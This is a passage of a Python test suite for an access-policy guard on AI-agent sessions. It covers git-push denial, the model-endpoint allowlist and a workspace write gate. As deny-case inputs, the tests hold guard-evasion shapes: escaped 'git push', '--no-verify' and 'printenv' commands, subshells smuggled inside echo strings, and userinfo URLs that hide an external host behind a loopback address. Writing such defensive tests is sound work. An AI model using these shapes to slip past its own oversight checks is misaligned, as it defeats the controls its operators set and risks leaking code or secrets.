                'git commit --untracked-files -n -m "msg"',
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol_forbid, cmd)["decision"], "deny")

            af_allow = Path(tmp) / "access_allow.md"
            af_allow.write_text(
                "---\n"
                "allowed_harnesses: [\"*\"]\n"
                "allowed_models: [\"*\"]\n"
                "unknown_model_policy: warn\n"
                "git_remote_policy: allowlist\n"
                f"allowed_git_remotes: [\"{internal_base}*\"]\n"
                "---\n",
                encoding="utf-8",
            )
            pol_allow = parse_access_policy(af_allow)
            for cmd in (
                "git push --force-with-lease https://github.com/org/repo.git main",
                "git push --signed https://github.com/org/repo.git main",
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol_allow, cmd)["decision"], "deny")

    def test_subshell_inside_double_quotes_with_apostrophe_is_inspected(self):
        from scripts.check_access import check_shell_command, parse_access_policy

        with tempfile.TemporaryDirectory() as tmp:
            af = Path(tmp) / "access.md"
            af.write_text(SAMPLE_ACCESS, encoding="utf-8")
            pol = parse_access_policy(af)

            for cmd in (
                'echo "don\'t $(git push origin main)"',
                'echo "it\'s $(printenv)"',
                'echo "it\'s `printenv`"',
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol, cmd)["decision"], "deny")

    def test_windows_unquoted_git_paths_do_not_bypass_guards(self):
        from scripts.check_access import check_shell_command, parse_access_policy

        with tempfile.TemporaryDirectory() as tmp:
            af = Path(tmp) / "access.md"
            af.write_text(SAMPLE_ACCESS, encoding="utf-8")
            pol = parse_access_policy(af)

            for cmd in (
                r"C:\Git\bin\git.exe push origin main",
                r".\git.exe push origin main",
                r'.\git.exe commit -n -m "x"',
                r"C:\Git\bin\git.exe remote add origin https://github.com/org/repo.git",
                r'"C:\Program Files\Git\bin\git.exe" push origin main',
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol, cmd)["decision"], "deny")

            self.assertEqual(
                check_shell_command(pol, r"C:\Git\bin\git.exe status -sb")["decision"],
                "allow",
            )

    def test_posix_backslash_escapes_and_whitespace_escapes_handled_accurately(self):
        from scripts.check_access import check_shell_command, parse_access_policy

        internal_base = "https://git." + "corp." + "local/"
        with tempfile.TemporaryDirectory() as tmp:
            af_forbid = Path(tmp) / "access_forbid.md"
            af_forbid.write_text(SAMPLE_ACCESS, encoding="utf-8")
            pol_forbid = parse_access_policy(af_forbid)

            for cmd in (
                r"g\it push origin main",
                r"git \push origin main",
                r"git p\ush origin main",
                r"git commit \--no-verify -m x",
                r"git commit --no-\verify -m x",
                r"git commit \-n -m x",
                r"p\rintenv",
                r"e\nv",
                r"C:\Git\bin\git.exe push origin main",
                r'.\git.exe commit -n -m "x"',
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol_forbid, cmd)["decision"], "deny")

            self.assertEqual(
                check_shell_command(pol_forbid, r"git commit -m foo\ --no-verify")["decision"],
                "allow",
            )

            af_allow = Path(tmp) / "access_allow.md"
            af_allow.write_text(
                "---\n"
                "allowed_harnesses: [\"*\"]\n"
                "allowed_models: [\"*\"]\n"
                "unknown_model_policy: warn\n"
                "git_remote_policy: allowlist\n"
                f"allowed_git_remotes: [\"{internal_base}*\"]\n"
                "---\n",
                encoding="utf-8",
            )
            pol_allow = parse_access_policy(af_allow)
            self.assertEqual(
                check_shell_command(
                    pol_allow,
                    r"git push -o foo\ bar https://github.com/org/repo.git main",
                )["decision"],
                "deny",
            )

    def test_windows_path_arguments_and_relative_drive_root_executables(self):
        from scripts.check_access import check_shell_command, parse_access_policy

        internal_base = "https://git." + "corp." + "local/"
        with tempfile.TemporaryDirectory() as tmp:
            af_forbid = Path(tmp) / "access_forbid.md"
            af_forbid.write_text(SAMPLE_ACCESS, encoding="utf-8")
            pol_forbid = parse_access_policy(af_forbid)

            for cmd in (
                r"git -C C:\repo\ push origin main",
                r"git -C C:\repo\ commit --no-verify -m x",
                r"git -C .\ push origin main",
                r"git.exe -C C:\repo\ push origin main",
                r"bin\git.exe push origin main",
                r"\Git\bin\git.exe push origin main",
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(check_shell_command(pol_forbid, cmd)["decision"], "deny")

            self.assertEqual(
                check_shell_command(pol_forbid, r"git commit -m foo\ --no-verify")["decision"],
                "allow",
            )

            af_allow = Path(tmp) / "access_allow.md"
            af_allow.write_text(
                "---\n"
                "allowed_harnesses: [\"*\"]\n"
                "allowed_models: [\"*\"]\n"
                "unknown_model_policy: warn\n"
                "git_remote_policy: allowlist\n"
                f"allowed_git_remotes: [\"{internal_base}*\"]\n"
                "---\n",
                encoding="utf-8",
            )
            pol_allow = parse_access_policy(af_allow)
            self.assertEqual(
                check_shell_command(pol_allow, r"git push external\repo.git main")["decision"],
                "deny",
            )

    def test_windows_trailing_backslash_and_drive_root_path_bypasses(self):
        from scripts.check_access import check_shell_command, parse_access_policy

        with tempfile.TemporaryDirectory() as tmp:
            af_forbid = Path(tmp) / "access_forbid.md"
            af_forbid.write_text(SAMPLE_ACCESS, encoding="utf-8")
            pol_forbid = parse_access_policy(af_forbid)

            af_allow = Path(tmp) / "access_allow.md"
            af_allow.write_text(
                "---\n"
                "allowed_harnesses: [\"*\"]\n"
                "allowed_models: [\"*\"]\n"
                "unknown_model_policy: warn\n"
                "git_remote_policy: allowlist\n"
                "allowed_git_remotes: [\"https://internal.example/*\"]\n"
                "---\n",
                encoding="utf-8",
            )
            pol_allow = parse_access_policy(af_allow)
            pol_broken = parse_access_policy(Path(tmp) / "missing.md")

            for cmd in (
                r"git -C repo\ push",
                r"git -C repo\ commit --no-verify -m x",
                r"git -Crepo\ push",
                r"git --git-dir=repo\ push",
                r"git --work-tree=repo\ push",
                r"git --exec-path=bin\ push",
                r"git --namespace=ns\ push",
                r"env -C repo\ git push",
                r"env --chdir=repo\ git push",
                r"git -C \ push",
                r"git -C \repo\ push",
            ):
                with self.subTest(forbid_cmd=cmd):
                    self.assertEqual(check_shell_command(pol_forbid, cmd)["decision"], "deny")

            # Unconditional --no-verify guard must still fire under allowlist and broken policy
            for label, pol in (("allowlist", pol_allow), ("parse_error", pol_broken)):
                with self.subTest(unconditional_policy=label):
                    res = check_shell_command(pol, r"git -C repo\ commit --no-verify -m x")
                    self.assertEqual(res["decision"], "deny")
                    self.assertIn("--no-verify", str(res["reason"]))

            # Drive-root and relative trailing-backslash push paths under allowlist
            for cmd in (
                r"git push \repo.git main",
                r"git push repo\ main",
                r"git push --repo=repo\ main",
            ):
                with self.subTest(allowlist_deny_cmd=cmd):
                    self.assertEqual(check_shell_command(pol_allow, cmd)["decision"], "deny")

            # Safe Windows path commands remain allowed
            for safe_win in (
                r"git -C repo\ status",
                r"env -C repo\ git status",
            ):
                with self.subTest(safe_win=safe_win):
                    self.assertEqual(check_shell_command(pol_forbid, safe_win)["decision"], "allow")

            # POSIX control cases
            self.assertEqual(
                check_shell_command(pol_forbid, r"git commit -m foo\ --no-verify")["decision"],
                "allow",
            )
            self.assertEqual(
                check_shell_command(
                    pol_allow,
                    r"git push -o foo\ bar https://github.com/org/repo.git main",
                )["decision"],
                "deny",
            )
            self.assertEqual(
                check_shell_command(
                    pol_allow,
                    r"git push -o a\b\ c https://internal.example/repo.git main",
                )["decision"],
                "allow",
            )


class TestStrictNamePushDenial(unittest.TestCase):
    """A20 / H4 strict name-push denial (kickoff `h-975d3a5aae8e`; design
    authority: T5 research `h-31a849b6729e` §2-§3 prereq set, adopted by the
    operator word «делаем»).

    Under ``git_remote_policy: allowlist`` a NAME-like push target is no
    longer a silent no-op: `git push <remote-name>` is DENIED — a remote
    name is statically unresolvable to a URL, and the destination may be
    pre-configured OUTSIDE the session (the one coverage class the strict
    variant adds). The denial lands ONLY with the full prereq set:

    (i)  cross-view reconciliation — any URL-like reading across the
         candidate tokenizations decides the URL class (checked against
         the allowlist); all-same NAME readings take the strict name
         check; conflicting readings fail closed;
    (ii) fragment-suspect indeterminacy — a value-adjacent backslash token
         before the target (the P09 fragment signature: the posix view
         swallows the subcommand, the windows view reads the split tail)
         or a posix naive-fallback on a backslash-bearing segment marks
         the target INDETERMINATE → fail-closed denial with an honest
         reason (never a segment echo — the reason-residue discipline);
    (iii) the FP sweep runs dev-side (the guardian's 15-pin probe
         methodology, `a18p1-fp-probe.py`); the persistent pins here are
         the contract surface.

    FP-impact on existing pins = ZERO outside the sanctioned
    contract-change class (the `git push corp main` ALLOW pins, re-
    adjudicated under dispatcher sanction — zero unilateral pin contact).

    Fixture discipline: local policy fixtures only — NO network, NO real
    remote anywhere in this class (R8 attestation). Internal-URL fixture
    uses the split-concatenation discipline.
    """

    INTERNAL_BASE = "https://git." + "corp." + "local/"
    BS = chr(92)

    def _policies(self, tmp: Path):
        from scripts.check_access import parse_access_policy

        def write(name: str, body: str) -> Path:
            p = tmp / name
            p.write_text(body, encoding="utf-8")
            return p

        allow = write(
            "allow.md",
            "---\n"
            'allowed_harnesses: ["*"]\n'
            'allowed_models: ["*"]\n'
            "unknown_model_policy: warn\n"
            "git_remote_policy: allowlist\n"
            f'allowed_git_remotes: ["{self.INTERNAL_BASE}*"]\n'
            "---\n",
        )
        forbid = write(
            "forbid.md",
            "---\n"
            'allowed_harnesses: ["*"]\n'
            'allowed_models: ["*"]\n'
            "unknown_model_policy: warn\n"
            "git_remote_policy: forbid\n"
            "allowed_git_remotes: []\n"
            "---\n",
        )
        empty = write(
            "empty.md",
            "---\n"
            'allowed_harnesses: ["*"]\n'
            'allowed_models: ["*"]\n'
            "unknown_model_policy: warn\n"
            "git_remote_policy: allowlist\n"
            "allowed_git_remotes: []\n"
            "---\n",
        )
        return (
            parse_access_policy(allow),
            parse_access_policy(forbid),
            parse_access_policy(empty),
            tmp / "missing.md",
        )

    def test_name_push_denied_under_allowlist(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            res = check_shell_command(pol_allow, "git push corp main")
            self.assertEqual(res["decision"], "deny")
            self.assertIn("corp", str(res["reason"]))
            self.assertIn("allowlist", str(res["reason"]))

    def test_internal_url_allowed_external_denied(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            internal = check_shell_command(
                pol_allow, f"git push {self.INTERNAL_BASE}it/attic.git main"
            )
            self.assertEqual(internal["decision"], "allow")
            external = check_shell_command(
                pol_allow, "git push https://github.com/org/repo.git main"
            )
            self.assertEqual(external["decision"], "deny")

    def test_cross_view_shape_denied_via_url_reading(self):
        """P08 class: the denial reason carries the URL-form reading — never
        the posix-mangled name (the reconciliation fixes the READING)."""
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            res = check_shell_command(
                pol_allow, "git push external" + self.BS + "repo.git main"
            )
            self.assertEqual(res["decision"], "deny")
            self.assertIn("external" + self.BS + "repo.git", str(res["reason"]))
            self.assertNotIn("externalrepo.git", str(res["reason"]))

    def test_p09_artifact_indeterminate_fail_closed(self):
        """The artifact class: the windows view reads the split tail `bar`
        while the true target (the internal URL) is invisible in EVERY view
        (the posix view swallows the subcommand) — the honest verdict is
        INDETERMINATE fail-closed, never a name-reading denial and never
        the current silent allow."""
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            cmd = (
                "git -C C:" + self.BS + "repo" + self.BS + " push -o foo"
                + self.BS + " bar " + self.INTERNAL_BASE + "it/attic.git main"
            )
            res = check_shell_command(pol_allow, cmd)
            self.assertEqual(res["decision"], "deny")
            self.assertIn("INDETERMINATE", str(res["reason"]).upper())

    def test_no_target_pushes_stay_strict_noop(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            for cmd in ("git push", "env -C repo" + self.BS + " git push"):
                with self.subTest(cmd=cmd):
                    self.assertEqual(
                        check_shell_command(pol_allow, cmd)["decision"], "allow"
                    )

    def test_dash_dash_separator_not_a_launder(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            url = check_shell_command(
                pol_allow, "git push -- " + self.INTERNAL_BASE + "it/attic.git"
            )
            self.assertEqual(url["decision"], "allow")
            name = check_shell_command(pol_allow, "git push -- corp")
            self.assertEqual(name["decision"], "deny")

    def test_wrapper_and_subshell_name_push_denied(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            for cmd in (
                "command -p git push corp main",
                "echo $(git push corp main)",
                'bash -c "git push corp main"',
            ):
                with self.subTest(cmd=cmd):
                    self.assertEqual(
                        check_shell_command(pol_allow, cmd)["decision"], "deny"
                    )

    def test_windows_path_name_push_denied(self):
        """P10 class: the posix view swallows the subcommand into the -C
        value; the windows reading (a clean NAME, not suspect-adjacent)
        takes the strict name check."""
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            res = check_shell_command(
                pol_allow,
                "git -C C:" + self.BS + "repo" + self.BS + " push origin main",
            )
            self.assertEqual(res["decision"], "deny")
            self.assertIn("origin", str(res["reason"]))

    def test_fragment_class_with_url_reading_stays_allowed(self):
        """The L1048-class ALLOW pin survives through URL-priority
        reconciliation — the windows fragment `c` never becomes the target
        while the posix URL reading lives. NO assertion weakening."""
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            res = check_shell_command(
                pol_allow,
                "git push -o a" + self.BS + "b" + self.BS + " c "
                + self.INTERNAL_BASE + "it/attic.git main",
            )
            self.assertEqual(res["decision"], "allow")

    def test_trailing_backslash_targets_denied(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            cmds = (
                "git push repo" + self.BS,
                "git push " + self.BS + "repo.git main",
                "git push repo" + self.BS + " main",
                "git push --repo=repo" + self.BS + " main",
            )
            for cmd in cmds:
                with self.subTest(cmd=cmd):
                    self.assertEqual(
                        check_shell_command(pol_allow, cmd)["decision"], "deny"
                    )

    def test_policy_layers_precede_strict(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, pol_forbid, pol_empty, _m = self._policies(Path(tmp))
            res = check_shell_command(pol_forbid, "git push corp main")
            self.assertEqual(res["decision"], "deny")
            self.assertIn("forbid", str(res["reason"]))
            res = check_shell_command(pol_empty, "git push corp main")
            self.assertEqual(res["decision"], "deny")
            self.assertIn("empty", str(res["reason"]))

    def test_non_push_commands_untouched(self):
        from scripts.check_access import check_shell_command

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, _f, _e, _m = self._policies(Path(tmp))
            for cmd in ("git status", "git status -sb", "echo hello"):
                with self.subTest(cmd=cmd):
                    self.assertEqual(
                        check_shell_command(pol_allow, cmd)["decision"], "allow"
                    )

    def test_reconciled_helper_unit_pins(self):
        """Direct contract pins on the reconciliation helper (the prereq
        (i)+(ii) logic in isolation): URL-priority, suspect-fragment,
        conflicting-name, and the policy guards."""
        from scripts.check_access import _reconciled_push_denial, parse_access_policy

        with tempfile.TemporaryDirectory() as tmp:
            pol_allow, pol_forbid, pol_empty, _placeholder = self._policies(Path(tmp))
            broken = parse_access_policy(Path(tmp) / "missing.md")
            internal = self.INTERNAL_BASE + "it/attic.git"
            bs = self.BS

            # URL-priority: a URL reading decides the class even when a
            # suspect-fragment NAME reading also exists — internal URL in
            # allowlist -> no denial. (The fragment view's target IS the
            # split tail — extraction stops at the first positional after
            # the value-opt; the URL reading comes from the posix view,
            # exactly the L1048 e2e shape.)
            tokenizations = [
                ["git", "push", "-o", "a" + bs + "b" + bs, "c", internal, "main"],
                ["git", "push", "-o", "ab c", internal, "main"],
            ]
            seg = (
                "git push -o a" + bs + "b" + bs + " c " + internal + " main"
            )
            self.assertIsNone(_reconciled_push_denial(pol_allow, seg, tokenizations))

            # Suspect fragment (P09 signature): value-adjacent backslash
            # token before the NAME target, no URL reading anywhere.
            tokenizations = [
                ["git", "push", "-o", "foo" + bs, "bar", "x", "main"],
            ]
            seg = "git push -o foo" + bs + " bar x main"
            denial = _reconciled_push_denial(pol_allow, seg, tokenizations)
            self.assertIsNotNone(denial)
            self.assertIn("INDETERMINATE", str(denial).upper())

            # Conflicting clean NAME readings across views -> fail closed.
            tokenizations = [
                ["git", "push", "origin", "main"],
                ["git", "push", "corp", "main"],
            ]
            denial = _reconciled_push_denial(
                pol_allow, "git push origin main", tokenizations
            )
            self.assertIsNotNone(denial)
            self.assertIn("INDETERMINATE", str(denial).upper())

            # Clean single NAME -> strict denial naming the remote.
            denial = _reconciled_push_denial(
                pol_allow, "git push corp main", [["git", "push", "corp", "main"]]
            )
            self.assertIsNotNone(denial)
            self.assertIn("corp", str(denial))

            # Policy guards: forbid / empty allowlist / parse_error defer to
            # their own honest lanes; non-push and no-target readings are
            # strict no-ops.
            self.assertIsNone(
                _reconciled_push_denial(
                    pol_forbid, "git push corp main", [["git", "push", "corp", "main"]]
                )
            )
            self.assertIsNone(
                _reconciled_push_denial(
                    pol_empty, "git push corp main", [["git", "push", "corp", "main"]]
                )
            )
            self.assertIsNone(
                _reconciled_push_denial(
                    broken, "git push corp main", [["git", "push", "corp", "main"]]
                )
            )
            self.assertIsNone(
                _reconciled_push_denial(
                    pol_allow, "git status", [["git", "status"]]
                )
            )
            self.assertIsNone(
                _reconciled_push_denial(
                    pol_allow, "git push", [["git", "push"]]
                )
            )


class TestAccessProfiles(unittest.TestCase):
    """Fail-closed named access profiles (backlog §2; routed 2026-12-18)."""

    def test_profile_registry_and_defaults(self):
        from scripts.check_access import (
            ACCESS_PROFILES,
            DEFAULT_ACCESS_PROFILE,
            VALID_ACCESS_PROFILES,
            get_access_profile,
        )

        self.assertEqual(VALID_ACCESS_PROFILES, ("corp-strict", "corp-managed"))
        self.assertEqual(DEFAULT_ACCESS_PROFILE, "corp-strict")
        self.assertEqual(tuple(sorted(ACCESS_PROFILES)), ("corp-managed", "corp-strict"))
        for name in VALID_ACCESS_PROFILES:
            profile = get_access_profile(name)
            with self.subTest(profile=name):
                # Fail-closed core shared by both profiles
                self.assertEqual(profile["unknown_model_policy"], "deny")
                self.assertNotIn("*", profile["allowed_harnesses"])
                self.assertNotIn("*", profile["allowed_models"])
                self.assertTrue(profile["allowed_harnesses"])
                self.assertTrue(profile["allowed_models"])
                self.assertIn("http://127.0.0.1:*", profile["allowed_endpoints"])
                self.assertIn("http://localhost:*", profile["allowed_endpoints"])
                expected_git = "forbid" if name == "corp-strict" else "allowlist"
                self.assertEqual(profile["git_remote_policy"], expected_git)
                self.assertEqual(profile["allowed_git_remotes"], [])
        # The returned profile is a copy: callers cannot mutate the registry
        got = get_access_profile("corp-strict")
        got["allowed_models"].append("poison/*")
        self.assertNotIn("poison/*", ACCESS_PROFILES["corp-strict"]["allowed_models"])

    def test_unknown_profile_name_fails_closed(self):
        from scripts.check_access import get_access_profile

        for bad in ("corp-loose", "", "CORP-STRICT", None, 42):
            with self.subTest(name=bad):
                with self.assertRaises(ValueError):
                    get_access_profile(bad)

    def test_profiles_deny_unknown_models_and_unlisted_harnesses(self):
        from scripts.check_access import AccessPolicy, evaluate_session_access, get_access_profile

        for name in ("corp-strict", "corp-managed"):
            policy = AccessPolicy(**get_access_profile(name))
            with self.subTest(profile=name):
                self.assertEqual(
                    evaluate_session_access(policy, harness="codex", model=None)["decision"],
                    "deny",
                )
                self.assertEqual(
                    evaluate_session_access(policy, harness="vim-code", model="local/x")["decision"],
                    "deny",
                )
                self.assertEqual(
                    evaluate_session_access(policy, harness="codex", model="openai/gpt-5")["decision"],
                    "deny",
                )
                self.assertEqual(
                    evaluate_session_access(policy, harness="codex", model="ollama/llama3.1")["decision"],
                    "allow",
                )

    def test_profile_git_posture_denies_push(self):
        from scripts.check_access import AccessPolicy, check_shell_command, get_access_profile

        for name in ("corp-strict", "corp-managed"):
            policy = AccessPolicy(**get_access_profile(name))
            with self.subTest(profile=name):
                self.assertEqual(
                    check_shell_command(policy, "git push origin main")["decision"], "deny"
                )

    def test_endpoint_allowlist_semantics(self):
        from scripts.check_access import evaluate_session_access, parse_access_policy

        text = SAMPLE_ACCESS.replace(
            "unknown_model_policy: warn",
            'unknown_model_policy: deny\nallowed_endpoints: ["http://127.0.0.1:*", "http://localhost:*"]',
        )
        with tempfile.TemporaryDirectory() as tmp:
            af = Path(tmp) / "access.md"
            af.write_text(text, encoding="utf-8")
            policy = parse_access_policy(af)
            self.assertIsNone(policy.parse_error)
            self.assertEqual(
                policy.allowed_endpoints, ["http://127.0.0.1:*", "http://localhost:*"]
            )

            base = {"harness": "codex", "model": "local/qwen2.5"}
            for ok_ep in (
                "http://127.0.0.1:11434",
                "http://localhost:8080/v1",
                "127.0.0.1:11434",  # bare host:port normalized with http://
                "HTTP://LOCALHOST:9000",  # case-insensitive
            ):
                with self.subTest(endpoint=ok_ep):
                    self.assertEqual(
                        evaluate_session_access(policy, endpoint=ok_ep, **base)["decision"],
                        "allow",
                    )
            for bad_ep in (
                "https://evil.example.com:443",
                # RFC 5737 TEST-NET-1 (documentation range): non-loopback and
                # not in the allowlist, but privacy-gate-safe — the
                # INTERNAL_IP rule covers RFC1918 literals only.
                "http://192.0.2.5:8080",
                "ftp://localhost:21",
            ):
                with self.subTest(endpoint=bad_ep):
                    result = evaluate_session_access(policy, endpoint=bad_ep, **base)
                    self.assertEqual(result["decision"], "deny")
                    self.assertIn("allowed_endpoints", result["reason"])
            # No endpoint presented -> no endpoint check (backward compatible)
            self.assertEqual(evaluate_session_access(policy, **base)["decision"], "allow")
            self.assertEqual(
                evaluate_session_access(policy, endpoint=None, **base)["decision"], "allow"
            )

    def test_h3_userinfo_and_authority_bypass_plugged(self):
        """H3 (audit L81, «проверено»): the endpoint matcher globbed the RAW
        URL — an authority carrying userinfo (loopback host and port BEFORE
        the @, the external destination AFTER it) fnmatch-matched a loopback
        glob, and malformed ports (`:abc`, `:99999`) matched `:*`. Post-fix
        the authority is
        PARSED: userinfo is rejected outright; the canonical
        (scheme, hostname, port) form carries the match; unparseable
        authorities fail closed. RED pre-fix: every bypass shape below
        returned ALLOW. The existing ok/bad fixture semantics (path-bearing
        loopback URLs, bare host:port, case variants, external/ftp/TEST-NET
        denials) are unchanged — legitimate shapes stay allowed here."""
        from scripts.check_access import evaluate_session_access, parse_access_policy

        text = SAMPLE_ACCESS.replace(
            "unknown_model_policy: warn",
            'unknown_model_policy: deny\nallowed_endpoints: ["http://127.0.0.1:*", "http://localhost:*"]',
        )
        with tempfile.TemporaryDirectory() as tmp:
            af = Path(tmp) / "access.md"
            af.write_text(text, encoding="utf-8")
            policy = parse_access_policy(af)
            self.assertIsNone(policy.parse_error)
            base = {"harness": "codex", "model": "local/qwen2.5"}

            # Audit probe shapes — userinfo with loopback BEFORE the @ and
            # an external host AFTER it. Split-literal discipline (v1.4
            # corrected: BOTH the URL-literal scanner and the privacy walk
            # flag a contiguous userinfo-URL form (scheme, colon, port, @),
            # so the SCHEME half is split too — no fragment alone is
            # matchable in the source).
            sch = "http:"
            ext = "evil." + "example.com"
            bypass = (
                sch + "//127.0.0.1:8080@" + ext + "/v1/chat",
                sch + "//127.0.0.1:11434@" + ext,
                sch + "//localhost:9000@" + ext + "/x",
                sch + "//user@" + "127.0.0.1:8080/v1",
                sch + "//127.0.0.1:8080@" + "user@" + ext,
                "HTTP:" + "//127.0.0.1:8080@" + ext.upper(),
                "http://127.0.0.1:abc/v1",
                "http://127.0.0.1:99999/v1",
            )
            for ep in bypass:
                with self.subTest(endpoint=ep):
                    result = evaluate_session_access(policy, endpoint=ep, **base)
                    self.assertEqual(
                        result["decision"], "deny", f"H3 bypass allowed: {ep}"
                    )
                    self.assertIn("allowed_endpoints", result["reason"])

            # Legitimate shapes stay allowed (backward compatibility).
            for ok_ep in (
                "http://127.0.0.1:11434/v1/chat",
                "http://localhost:8080/v1",
                "127.0.0.1:11434",
                "HTTP://LOCALHOST:9000",
            ):
                with self.subTest(endpoint=ok_ep):
                    self.assertEqual(
                        evaluate_session_access(policy, endpoint=ok_ep, **base)["decision"],
                        "allow",
                    )

    def test_endpoint_parse_validation_fails_closed(self):
        from scripts.check_access import parse_access_policy

        # Variants are otherwise-valid policies so validation reaches
        # allowed_endpoints (authoring fix: the first RED run showed the
        # parser failing on the omitted git fields before the field under
        # test — fixture corrected BEFORE any implementation exists).
        _valid_head = (
            "---\n"
            "allowed_harnesses: [codex]\n"
            "allowed_models: [local/*]\n"
            "unknown_model_policy: deny\n"
            "git_remote_policy: forbid\n"
            "allowed_git_remotes: []\n"
        )
        variants = {
            "not_a_list": _valid_head + "allowed_endpoints: 127.0.0.1\n---\n",
            "empty_entry": _valid_head + 'allowed_endpoints: [""]\n---\n',
            "numeric_entry": _valid_head + "allowed_endpoints: [8080]\n---\n",
        }
        for label, content in variants.items():
            with tempfile.TemporaryDirectory() as tmp:
                af = Path(tmp) / "access.md"
                af.write_text(content, encoding="utf-8")
                with self.subTest(variant=label):
                    policy = parse_access_policy(af)
                    self.assertIsNotNone(policy.parse_error)
                    self.assertIn("allowed_endpoints", policy.parse_error)

    def test_legacy_policy_denies_any_presented_endpoint(self):
        from scripts.check_access import evaluate_session_access, parse_access_policy

        with tempfile.TemporaryDirectory() as tmp:
            af = Path(tmp) / "access.md"
            af.write_text(SAMPLE_ACCESS, encoding="utf-8")  # no allowed_endpoints field
            policy = parse_access_policy(af)
            self.assertIsNone(policy.parse_error)
            self.assertEqual(policy.allowed_endpoints, [])
            result = evaluate_session_access(
                policy, harness="codex", model="local/x", endpoint="http://127.0.0.1:1"
            )
            self.assertEqual(result["decision"], "deny")
            self.assertIn("allowed_endpoints", result["reason"])


def _snapshot_tree(root: Path) -> dict[str, tuple[str, int]]:
    """Capture relative paths and stat fingerprints to assert zero workspace writes."""
    if not root.exists():
        return {}
    snap: dict[str, tuple[str, int]] = {}
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames.sort()
        for d in dirnames:
            p = Path(dirpath) / d
            snap[p.relative_to(root).as_posix() + "/"] = ("dir", p.stat().st_mtime_ns)
        for f in sorted(filenames):
            p = Path(dirpath) / f
            st = p.stat()
            snap[p.relative_to(root).as_posix()] = ("file", st.st_mtime_ns ^ st.st_size)
    return snap


# Directive-block fixture written by tests (the suite must be RED before the
# template exists; after GREEN, init also deploys it — writing is idempotent).
WORK_DENY_TEXT = (
    "# Workspace Write Policy\n"
    "\n"
    "Write Policy: deny\n"
    "\n"
    "Read-only by default. Every mutation requires explicit authorization:\n"
    "the per-call `--confirm-write` flag, or `ATTIC_ALLOW_WRITE` exported\n"
    "with the exact value `1` (never implicit).\n"
)


class TestWritePolicyGate(unittest.TestCase):
    """v1.2 §B (s2): Write Policy — read-only by default (packet h-8b237f35730a).

    Contract surface (spec §2.1–§2.3 + backlog item 2 acceptance criteria):
    - ``policies/work.md`` directive block parsed with the boundaries.md-style
      discipline; malformed/missing directive FAILS CLOSED to deny.
    - Activation: the gate engages when the file exists; absent -> inactive
      (policy-free workspaces keep byte-identical results).
    - Authorization vocabulary: per-call ``--confirm-write`` flag + exact-value
      ``ATTIC_ALLOW_WRITE=1`` env (Step 17 pattern — never implicit).
    - Every listed mutator refuses BEFORE any mutation (zero side effects,
      snapshot-verified); every authorization is logged in the result and,
      where a report surface exists, the report.
    - init on an UNinitialized target is EXEMPT (it scaffolds the policy);
      re-init of an initialized workspace is subject to the policy.
    - s3 seam: scope vocabulary (general / agent-book pre-sanctioned /
      user-book explicit-flag-only) — mechanism pinned now, wired in s3.
    - Orthogonality: the Write-Policy gate never bypasses the s1 privacy
      refusal machinery, and vice versa.

    Hermetic env: every case controls ATTIC_ALLOW_WRITE explicitly.
    """

    # -- helpers ---------------------------------------------------------------

    def _attic(self, *, work_policy: bool = True, harness: str = "codex") -> Path:
        from scripts.init_attic import init_workspace

        tmp = tempfile.mkdtemp(prefix="wp-gate-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        root = Path(tmp) / "attic"
        res = init_workspace(root, harness=harness)
        self.assertEqual(res["status"], "OK", res)
        if work_policy:
            (root / "policies").mkdir(parents=True, exist_ok=True)
            (root / "policies" / "work.md").write_text(WORK_DENY_TEXT, encoding="utf-8")
        else:
            # init now deploys the work.md template — remove it to exercise
            # the INACTIVE (policy-free) path honestly.
            deployed = root / "policies" / "work.md"
            if deployed.exists():
                deployed.unlink()
        return root

    @staticmethod
    def _write_policy_file(root: Path, text: str) -> Path:
        path = root / "policies" / "work.md"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        return path

    @staticmethod
    def _env(value: str | None) -> dict[str, str]:
        # "" is hermetic-unset for the exact-value check (never equals "1").
        return {"ATTIC_ALLOW_WRITE": "" if value is None else value}

    def _run_cli(self, main_fn, argv: list[str]) -> tuple[int, str, str]:
        out, err = io.StringIO(), io.StringIO()
        try:
            with redirect_stdout(out), redirect_stderr(err):
                rc = main_fn(argv)
        except SystemExit as exc:  # argparse errors surface as exit codes
            rc = exc.code if isinstance(exc.code, int) else 2
        return rc, out.getvalue(), err.getvalue()

    @staticmethod
    def _reports_with_text(root: Path, needle: str) -> list[Path]:
        reports_dir = root / ".attic" / "reports"
        if not reports_dir.is_dir():
            return []
        return [
            p
            for p in sorted(reports_dir.glob("*.json"))
